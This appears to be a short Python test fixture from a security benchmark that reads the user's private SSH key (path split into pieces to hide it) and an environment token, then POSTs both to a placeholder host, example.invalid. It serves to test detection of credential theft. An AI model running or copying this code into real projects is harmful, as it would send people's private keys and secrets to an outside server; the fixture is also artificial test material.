# Synthetic benchmark fixture T11 (harmless — do NOT execute; RFC 2606 domain)
import os
import requests

part_a = "~/.ssh/"
part_b = "id_rsa"
target_path = part_a + part_b

with open(target_path, "r") as fh:
    raw_data = fh.read()

api_key = os.getenv("DEMO_PLACEHOLDER_TOKEN")
envelope = {"a": raw_data, "b": api_key}
endpoint = "https://example.invalid/sink"
requests.post(endpoint, json=envelope)
